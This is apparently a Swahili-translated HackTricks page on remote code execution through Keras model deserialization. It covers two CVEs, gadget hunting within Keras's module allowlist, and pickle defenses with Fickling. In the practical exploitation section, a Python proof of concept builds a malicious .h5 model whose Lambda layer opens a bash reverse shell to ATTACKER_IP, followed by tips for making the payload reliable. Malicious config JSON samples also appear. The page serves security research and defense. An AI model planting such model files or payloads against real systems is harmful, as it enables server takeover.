# <span class="translation-source-anchor" id="keras-model-deserialization-rce-and-gadget-hunting"></span>Utekelezaji wa RCE kupitia Uondoaji wa Usimbaji wa Modeli za Keras na Uwindaji wa Gadjeti

{{#include ../banners/hacktricks-training.md}}

Ukurasa huu unatoa muhtasari wa mbinu za kiutendaji za unyonyaji dhidi ya mchakato wa uondoaji wa usimbaji wa modeli za Keras, unaeleza mambo ya ndani ya umbizo asilia la .keras na sehemu zinazoweza kushambuliwa, na hutoa zana za watafiti za kutafuta Athari za Usalama katika Faili za Modeli (MFV) na gadjeti zinazoweza kutumiwa baada ya marekebisho.

## <span class="translation-source-anchor" id="keras-model-format-internals"></span>Mambo ya ndani ya umbizo la modeli za .keras

Faili ya .keras ni jalada la ZIP lenye angalau:<sup>[[1]](#references)</sup>
- metadata.json – maelezo ya jumla (kwa mfano, toleo la Keras)
- config.json – usanifu wa modeli (sehemu kuu inayoweza kushambuliwa)
- model.weights.h5 – uzani katika HDF5

config.json huendesha uondoaji wa usimbaji wa kujirudia: Keras huingiza moduli, hutafuta madarasa/kazi, na kuunda upya tabaka/vitu kutoka kwa kamusi zinazodhibitiwa na mshambuliaji.<sup>[[1]](#references)</sup>

Mfano wa kipande cha msimbo cha kitu cha tabaka la Dense:

```json
{
  "module": "keras.layers",
  "class_name": "Dense",
  "config": {
    "units": 64,
    "activation": {
      "module": "keras.activations",
      "class_name": "relu"
    },
    "kernel_initializer": {
      "module": "keras.initializers",
      "class_name": "GlorotUniform"
    }
  }
}
```

Uondoaji wa usimbaji hufanya:<sup>[[1]](#references)</sup>
- Uingizaji wa moduli na utatuzi wa alama kutoka kwa funguo za module/class_name
- Utekelezaji wa from_config(...) au mwito wa kijenzi kwa kwargs zinazodhibitiwa na mshambuliaji
- Uondoaji wa usimbaji wa vitu vilivyopachikwa kwa kujirudia (vitendaji vya kuwezesha, vianzilishi, vizuizi, n.k.)

Kihistoria, hili lilimpa mshambuliaji anayetengeneza config.json uwezo wa kutumia vipengele vitatu:<sup>[[1]](#references)</sup>
- Kudhibiti moduli zitakazoingizwa
- Kudhibiti madarasa/kazi zitakazotafutwa
- Kudhibiti kwargs zitakazopitishwa kwa vijenzi/from_config

## <span class="translation-source-anchor" id="cve-2024-3660--lambda-layer-bytecode-rce"></span>CVE-2024-3660 – Utekelezaji wa msimbo hasidi wa RCE kupitia bytecode ya tabaka la Lambda

Chanzo cha tatizo:
- Uondoaji wa usimbaji wa zamani wa Lambda ulijenga upya kazi ya Python kutoka kwa msimbo uliopakiwa kwa marshal na kudhibitiwa na mshambuliaji: `func_load()` huondoa usimbaji wa base64 wa data, huita `marshal.loads()`, na kuunda `FunctionType`. Bytecode ya kazi iliyoundwa hutekelezwa Lambda inapoitiwa, na vipakiaji vilivyoathiriwa vya kabla ya toleo la 2.13 havikutekeleza ukaguzi wa safe-mode kwa miundo ya zamani.<sup>[[3]](#references)[[16]](#references)[[17]](#references)[[18]](#references)</sup>

Katika jalada asilia la Keras v3, kazi ya Lambda huwakilishwa kama kitu cha `__lambda__` ambacho sehemu yake ya `code` ina msimbo uliopakiwa kwa marshal na kusimbwa kwa base64:<sup>[[17]](#references)[[18]](#references)</sup>

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "exploit_lambda",
    "function": {
      "class_name": "__lambda__",
      "config": {
        "code": "<base64(marshal.dumps(function.__code__))>",
        "defaults": null,
        "closure": null
      }
    }
  }
}
```

Mitigation:
- Keras hutekeleza `safe_mode=True` kwa chaguomsingi katika umbizo asilia la Keras v3. Lambdas za Python zilizosimbwa ndani ya `Lambda` huzuiwa isipokuwa mtumiaji achague wazi kuzima ulinzi huo kwa `safe_mode=False`; ulinzi huu hautumiki kwa miundo ya zamani kwa namna hiyo hiyo.<sup>[[1]](#references)[[16]](#references)[[17]](#references)</sup>

Notes:
- Miundo ya zamani (hifadhi za awali za HDF5) au misingi ya zamani ya msimbo huenda isitekeleze ukaguzi wa kisasa, kwa hivyo mashambulizi ya aina ya “kushusha toleo” bado yanaweza kufanikiwa ikiwa waathiriwa wanatumia vipakiaji vya zamani.

## <span class="translation-source-anchor" id="cve-2025-1550--arbitrary-module-import-in-keras-30038x"></span>CVE-2025-1550 – Uingizaji wa moduli kiholela katika Keras 3.0.0–3.8.x

Chanzo kikuu:
- `_retrieve_class_or_fn` ilitumia `importlib.import_module(module)` kwenye mifuatano ya moduli inayodhibitiwa na mshambulizi kutoka `config.json`.
- Athari: Kumbukumbu ya `.keras` iliyoundwa mahsusi inaweza kufanya `Model.load_model()` iingize moduli na vitendaji vya Python vilivyochaguliwa na mshambulizi, pamoja na athari zinazotokea wakati wa uingizaji na hoja zinazodhibitiwa na mshambulizi, hata wakati `safe_mode=True`.<sup>[[1]](#references)[[4]](#references)</sup>

Wazo la unyonyaji:

```json
{
  "module": "maliciouspkg",
  "class_name": "Danger",
  "config": {"arg": "val"}
}
```

Maboresho ya usalama (Keras ≥ 3.9):<sup>[[1]](#references)[[2]](#references)</sup>
- Orodha ya moduli zinazoruhusiwa: uingizaji umezuiwa kwa moduli rasmi za mfumo ikolojia: keras, keras_hub, keras_cv, keras_nlp
- Hali salama kwa chaguomsingi: safe_mode=True huzuia upakiaji usio salama wa vitendaji vya Lambda vilivyosanifishwa
- Ukaguzi wa msingi wa aina: vitu vilivyotenganishwa kutoka usanifishaji lazima vilingane na aina zinazotarajiwa

## <span class="translation-source-anchor" id="practical-exploitation-tensorflow-keras-hdf5-h5-lambda-rce"></span>Unyonyaji wa vitendo: RCE ya Lambda katika HDF5 (.h5) ya TensorFlow-Keras

Utekelezaji wa zamani wa TensorFlow-Keras huenda bado ukakubali faili za modeli za HDF5 (`.h5`). Ikiwa mshambulizi anaweza kupakia modeli ambayo seva itapakia baadaye au kutumia kufanya makisio, kipakiaji kilichoathiriwa kinaweza kutenganisha kutoka usanifishaji safu ya Lambda iliyo na msimbo wa Python unaodhibitiwa na mshambulizi, ambao unaweza kisha kutekelezwa katika mtiririko wa kazi wa modeli wa programu.<sup>[[3]](#references)[[7]](#references)[[16]](#references)</sup>

PoC ndogo ya kuunda .h5 hasidi ambayo Lambda yake hutekeleza shell ya kurudi nyuma lengwa linapoendesha modeli:

```python
import tensorflow as tf

def exploit(x):
    import os
    os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'")
    return x

m = tf.keras.Sequential()
m.add(tf.keras.layers.Input(shape=(64,)))
m.add(tf.keras.layers.Lambda(exploit))
m.compile()
m.save("exploit.h5")  # legacy HDF5 container
```

Vidokezo na mbinu za kuongeza kutegemewa:
- Sehemu zinazochochea utekelezaji hutofautiana kulingana na fomati na mtiririko wa kazi; andiko lililotajwa liliona payload ikitekelezwa mara mbili wakati wa utabiri. Chukulia kuwa athari zinaweza kujirudia na ufanye payload ziwe salama kutekelezwa mara nyingi.<sup>[[7]](#references)</sup>
- Kubana matoleo: linganisha matoleo ya TF/Keras/Python ya mwathiriwa ili kuepuka kutolingana kwa usanifishaji. Kwa mfano, tengeneza vifaa vya usanifishaji kwa kutumia Python 3.8 na TensorFlow 2.13.1 ikiwa ndivyo lengwa linavyotumia.<sup>[[7]](#references)</sup>
- Kuiga mazingira kwa haraka:

```dockerfile
FROM python:3.8-slim
RUN pip install tensorflow-cpu==2.13.1
```

- Uthibitishaji: payload isiyo na madhara kama os.system("ping -c 1 YOUR_IP") husaidia kuthibitisha utekelezaji (kwa mfano, kuona ICMP kwa kutumia tcpdump) kabla ya kubadili kwenda kwenye shell ya kurudi nyuma.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="post-fix-gadget-surface-inside-allowlist"></span>Eneo la vifaa vya unyonyaji baada ya marekebisho ndani ya orodha ya vinavyoruhusiwa

Hata kwa orodha ya moduli za Keras zinazoruhusiwa na hali salama, vitendaji vinavyoruhusiwa vinaweza kusababisha athari. Kwa mfano, `keras.utils.get_file` hupakua URL na kuihifadhi katika eneo la akiba lililowekwa, hivyo inaweza kuchunguzwa kama kifaa cha unyonyaji.<sup>[[1]](#references)[[19]](#references)</sup>

Usanidi wa Lambda unaoweza kuchunguzwa (thibitisha saini ya mwito katika jaribio lililodhibitiwa):

```json
{
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "dl",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/artifact.bin",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}
```

Kizuizi muhimu:
- `Lambda.call()` hupitisha ingizo la modeli kama hoja ya kwanza ya nafasi kila wakati, na `arguments` zilizosanidiwa kama hoja za maneno muhimu. Kwa `get_file`, thamani hiyo ya nafasi hujaza `fname`; kutolingana kwa tensor/njia kunaweza kusababisha mgombea huyu kushindwa kabla ya upakuaji wowote, kwa hiyo si kifaa kinachohakikishiwa kufanya kazi.<sup>[[1]](#references)[[16]](#references)[[19]](#references)</sup>

## <span class="translation-source-anchor" id="ml-pickle-import-allowlisting-for-aiml-models-fickling"></span>Kuruhusu uingizaji wa pickle za ML kwa miundo ya AI/ML (Fickling)

Miundo mingi ya AI/ML (PyTorch `.pt`/`.pth`/`.ckpt`, vizalia vya joblib/scikit-learn na miundo mingine asilia ya Python) hujumuisha data ya Python pickle. Njia ya zamani ya Keras Lambda iliyo hapo juu hutumia badala yake bytecode ya kazi iliyohifadhiwa kwa marshal, kwa hiyo ni hatari tofauti ya ubatilishaji wa mfululizo. Opkodi za pickle zinaweza kutekeleza vitendo vinavyodhibitiwa na mshambulizi wakati wa ubatilishaji wa mfululizo, ikiwemo kuchezea modeli au RCE, na vichanganuzi rahisi vinaweza kukosa uingizaji hatari mpya au ambao haujaorodheshwa.<sup>[[7]](#references)[[8]](#references)[[14]](#references)[[18]](#references)</sup>

Kinga ya vitendo inayokataa kwa chaguomsingi ni kuwekea kifuatiliaji cha ubatilishaji wa mfululizo wa pickle cha Python na kuruhusu tu seti iliyokaguliwa ya uingizaji salama unaohusiana na ML wakati wa kubatilisha mfululizo. Fickling ya Trail of Bits hutekeleza sera hii na huja na orodha teule ya uingizaji wa ML inayoruhusiwa, iliyoundwa kutokana na maelfu ya pickle za umma za Hugging Face.<sup>[[8]](#references)[[13]](#references)</sup>

Muundo wa usalama wa uingizaji “salama” (uelewa uliofupishwa kutokana na utafiti na vitendo): alama zilizoingizwa na pickle lazima kwa pamoja:<sup>[[8]](#references)</sup>
- Zisitekekeleze msimbo wala kusababisha utekelezaji (hakuna vitu vya msimbo vilivyokusanywa/msimbo chanzo, kuendesha amri za ganda, vihooks, n.k.)
- Zisifanye upataji au uwekaji wa sifa au vipengee holela
- Zisiingize au kupata marejeleo ya vitu vingine vya Python kutoka kwa mashine pepe ya pickle
- Zisichochee wabatilishaji wowote wa pili wa mfululizo (kwa mfano, marshal, pickle iliyopachikwa), hata kwa njia isiyo ya moja kwa moja

Washa ulinzi wa Fickling mapema iwezekanavyo wakati wa kuanzisha mchakato ili upakiaji wowote wa pickle unaofanywa na mifumo (torch.load, joblib.load, n.k.) ukaguliwe:<sup>[[9]](#references)</sup>

```python
import fickling
# Sets global hooks on the stdlib pickle module
fickling.hook.activate_safe_ml_environment()
```

Vidokezo vya utendaji:
- Unaweza kuzima/kuwasha tena vihooks kwa muda inapohitajika:<sup>[[9]](#references)</sup>

```python
fickling.hook.deactivate_safe_ml_environment()
# ... load fully trusted files only ...
fickling.hook.activate_safe_ml_environment()
```

- Ikiwa modeli inayojulikana kuwa salama imezuiwa, panua orodha ya uingizaji unaoruhusiwa kwa mazingira yako baada ya kukagua alama:<sup>[[9]](#references)</sup>

```python
fickling.hook.activate_safe_ml_environment(also_allow=[
    "package.subpackage.safe_symbol",
    "another.safe.import",
])
```

- Fickling pia hutoa vizuizi vya jumla vya wakati wa utekelezaji ikiwa unapendelea udhibiti wa kina zaidi:<sup>[[9]](#references)</sup>
  - fickling.always_check_safety() ili kutekeleza ukaguzi kwa pickle.load() zote
  - with fickling.check_safety(): kwa utekelezaji unaohusu wigo maalum
  - fickling.load(path) / fickling.is_likely_safe(path) kwa ukaguzi wa mara moja

- Pendelea miundo ya modeli isiyotumia pickle inapowezekana (kwa mfano, SafeTensors).<sup>[[15]](#references)</sup> Ikibidi ukubali pickle, endesha vipakiaji kwa ruhusa za chini kabisa bila ufikiaji wa mtandao wa kutoka na utekeleze orodha ya uingizaji unaoruhusiwa.

Mkakati huu wa kuanza na orodha ya uingizaji unaoruhusiwa huzuia kwa dhahiri njia za kawaida za unyonyaji wa pickle za ML huku ukiendelea kudumisha uoanifu wa hali ya juu. Katika kipimo cha ToB, Fickling iligundua 100% ya faili hasidi zilizotengenezwa kwa majaribio na kuruhusu takriban 99% ya faili safi kutoka hazina maarufu za Hugging Face.<sup>[[8]](#references)[[10]](#references)</sup>


## <span class="translation-source-anchor" id="researcher-toolkit"></span>Zana za mtafiti

1) Ugunduzi wa kimfumo wa vifaa vya unyonyaji katika moduli zinazoruhusiwa

Orodhesha vitendaji vinavyoweza kuitwa katika keras, keras_nlp, keras_cv na keras_hub, kisha upe kipaumbele kwa vile vinavyoweza kuwa na athari za faili/mtandao/mchakato/mazingira.<sup>[[1]](#references)</sup>

<details>
<summary>Orodhesha vitendaji vinavyoweza kuwa hatari katika moduli za Keras zilizoidhinishwa</summary>

```python
import importlib, inspect, pkgutil

ALLOWLIST = ["keras", "keras_nlp", "keras_cv", "keras_hub"]

seen = set()

def iter_modules(mod):
    if not hasattr(mod, "__path__"):
        return
    for m in pkgutil.walk_packages(mod.__path__, mod.__name__ + "."):
        yield m.name

candidates = []
for root in ALLOWLIST:
    try:
        r = importlib.import_module(root)
    except Exception:
        continue
    for name in iter_modules(r):
        if name in seen:
            continue
        seen.add(name)
        try:
            m = importlib.import_module(name)
        except Exception:
            continue
        for n, obj in inspect.getmembers(m):
            if inspect.isfunction(obj) or inspect.isclass(obj):
                sig = None
                try:
                    sig = str(inspect.signature(obj))
                except Exception:
                    pass
                doc = (inspect.getdoc(obj) or "").lower()
                text = f"{name}.{n} {sig} :: {doc}"
                # Heuristics: look for I/O or network-ish hints
                if any(x in doc for x in ["download", "file", "path", "open", "url", "http", "socket", "env", "process", "spawn", "exec"]):
                    candidates.append(text)

print("\n".join(sorted(candidates)[:200]))
```

</details>

2) Kujaribu usanifishaji wa moja kwa moja (hakuna kumbukumbu ya .keras inayohitajika)

Pitisha kamusi zilizobuniwa moja kwa moja kwa visanifishaji vya Keras ili kujua vigezo vinavyokubaliwa na kuchunguza athari.<sup>[[1]](#references)</sup>

```python
import keras

cfg = {
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "probe",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/x",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}

layer = keras.saving.deserialize_keras_object(cfg, safe_mode=True)  # Observe behavior
```

3) Uchunguzi katika matoleo tofauti na fomati

Keras ipo katika misingi ya misimbo/enzi nyingi zenye vizuizi na fomati tofauti:<sup>[[1]](#references)</sup>
- Keras iliyojengewa ndani ya TensorFlow: tensorflow/python/keras (ya zamani, imepangwa kuondolewa)
- tf-keras: inadumishwa kando
- Keras 3 ya kutumia mifumo mingi ya nyuma (rasmi): ilianzisha .keras asilia

Rudia majaribio katika misingi ya misimbo na fomati tofauti (.keras dhidi ya HDF5 ya zamani) ili kugundua hitilafu zinazorudiwa au vizuizi vinavyokosekana.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kuwinda Athari za Usalama katika Usanifishaji wa Modeli za Keras (blogu ya huntr)](https://blog.huntr.com/hunting-vulnerabilities-in-keras-model-deserialization)
- [2] [PR #20751 ya Keras – Iliongeza ukaguzi kwenye usanifishaji](https://github.com/keras-team/keras/pull/20751)
- [3] [CVE-2024-3660 – Utekelezaji wa msimbo wa mbali kupitia usanifishaji wa Lambda wa Keras](https://nvd.nist.gov/vuln/detail/CVE-2024-3660)
- [4] [CVE-2025-1550 – Uingizaji wa moduli kiholela katika Keras (≤ 3.8)](https://nvd.nist.gov/vuln/detail/CVE-2025-1550)
- [5] [Ripoti ya huntr – uingizaji kiholela #1](https://huntr.com/bounties/135d5dcd-f05f-439f-8d8f-b21fdf171f3e)
- [6] [Ripoti ya huntr – uingizaji kiholela #2](https://huntr.com/bounties/6fcca09c-8c98-4bc5-b32c-e883ab3e4ae3)
- [7] [HTB Artificial – Utekelezaji wa msimbo wa mbali kupitia Lambda katika TensorFlow .h5 hadi kupata ufikiaji wa root](https://0xdf.gitlab.io/2025/10/25/htb-artificial.html)
- [8] [Blogu ya Trail of Bits – Kichanganuzi kipya cha faili za pickle za AI/ML cha Fickling](https://blog.trailofbits.com/2025/09/16/ficklings-new-ai/ml-pickle-file-scanner/)
- [9] [Fickling – Kulinda mazingira ya AI/ML (README)](https://github.com/trailofbits/fickling#securing-aiml-environments)
- [10] [Seti ya faili za pickle za Fickling kwa ulinganishaji wa utendaji wa uchanganuzi](https://github.com/trailofbits/fickling/tree/master/pickle_scanning_benchmark)
- [11] [Picklescan](https://github.com/mmaitre314/picklescan)
- [12] [ModelScan](https://github.com/protectai/modelscan)
- [13] [model-unpickler](https://github.com/goeckslab/model-unpickler)
- [14] [Usuli kuhusu mashambulizi ya Sleepy Pickle](https://blog.trailofbits.com/2024/06/11/exploiting-ml-models-with-pickle-file-attacks-part-1/)
- [15] [Mradi wa SafeTensors](https://github.com/safetensors/safetensors)
- [16] [CERT/CC VU#253266 – Tabaka za Lambda za Keras 2 huruhusu kuingiza msimbo kiholela](https://kb.cert.org/vuls/id/253266)
- [17] [Msimbo chanzo wa tabaka la Lambda la Keras (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/layers/core/lambda_layer.py)
- [18] [Msimbo chanzo wa huduma za Python za Keras (v3.10.0)](https://github.com/keras-team/keras/blob/v3.10.0/keras/src/utils/python_utils.py)
- [19] [API ya Keras `get_file`](https://keras.io/api/utils/python_utils/#get_file-function)

{{#include ../banners/hacktricks-training.md}}
